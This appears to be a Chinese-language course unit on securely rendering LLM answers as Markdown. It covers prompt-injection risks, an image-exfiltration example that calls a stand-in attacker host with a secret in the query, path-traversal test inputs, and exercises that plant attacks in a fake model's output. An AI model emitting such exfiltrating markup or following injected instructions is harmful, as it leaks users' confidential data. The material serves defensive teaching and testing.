# 18d 富文本与安全渲染

> 前端：`apps/web/components/Markdown.tsx`、`lib/rehypeEvidence.ts`、源码页 `app/repos/[id]/source/page.tsx`。
> 后端：`GET /v1/repos/{id}/source`。实验脚本：`18d_rendering.py`。结果见 `docs/notes.md` §5。基于 18b / 18c 扩展。

## 需要掌握的

- **模型输出是不可信输入**：回答里可能复述工具结果里的注入内容（第 12、15、16 周都测过注入），渲染时要当成用户输入对待
- **三类风险**：原始 HTML（`<script>`、`onerror`）；危险链接（`javascript:`、`data:`）；
  **图片外带数据**（注入让模型输出 `![](https://攻击者/?q=机密)`，浏览器一渲染就发出请求，用户什么都不用点）。
  前两类主流库默认就挡住了，第三类默认**不挡**
- **防护写在渲染配置里**：不渲染原始 HTML、只放行 http(s) / mailto / 站内链接、图片一律不加载（显示为占位文字）、
  外部链接加 `rel="noopener noreferrer nofollow"`
- **流式 Markdown 的问题**：回答没写完时，`**粗体` 和表格的 `|---|` 会先以原始符号出现，等闭合符号到了才变成格式；
  专门的库（streamdown）会先把没闭合的标记补全再渲染
- **证据可点**：回答里的 `文件:行号`、文档路径在渲染时变成链接，点开看源码并定位到那一行；
  后端的源码接口只读仓库里的 `.py` / `.md`，路径解析后必须还在仓库里
- 代码高亮（rehype-highlight）、复制按钮

## 不需要关心的

- 数学公式、Mermaid 图：本产品的回答里用不到
- 浏览器端的 HTML 消毒（DOMPurify）：不渲染原始 HTML 就用不上
- CSP（Content Security Policy，内容安全策略）响应头：是图片外带的第二道防线，放到第 19 周部署时配

## 练习

1. 后端源码接口 + 路径攻击 pytest（`..`、绝对路径、NUL 字节、非 .py/.md、`.git/config`、行号越界）
2. 前端用 react-markdown + remark-gfm + rehype-highlight 渲染回答，写 rehype 插件把证据变成链接（vitest），加复制按钮和源码页
3. 把 12 种攻击写进假模型的回答，经过完整的流式链路渲染；本机起一个"攻击者"服务器数收到的请求；
   对照组用两个库的默认配置
4. 1.2 万字、带代码块和表格的回答：react-markdown vs streamdown，按帧合并 vs 每个事件一次更新；
   流式过程中每 50 毫秒采样，数露出原始 Markdown 符号的次数和布局跳动

## 提示

- 假模型的回答用 `FAKE_ANSWER_FILE` 指定，`FAKE_TOKEN_CHARS=3` 按 3 个字符切 token（默认按空白切，`**粗体**` 不会被切开，测不出流式问题）
- react-markdown 的 `components.a` 覆盖时要把 `className` 传下去，否则插件加的 class 会丢（实际踩到了）

## 讲给我听（检查题）

1. react-markdown 默认就不执行 `<script>`、会去掉 `javascript:` 链接，为什么还要自己配？
2. 图片外带数据为什么危险？用户需要点什么吗？除了不加载图片，还有什么办法？
3. 源码接口为什么先 `resolve()` 再判断是否在仓库里？只检查字符串里有没有 `..` 有什么问题？
4. 为什么最后选 react-markdown 而不是专为流式设计的 streamdown？
5. 证据链接点开后找不到对应的行，界面应该怎么表现？
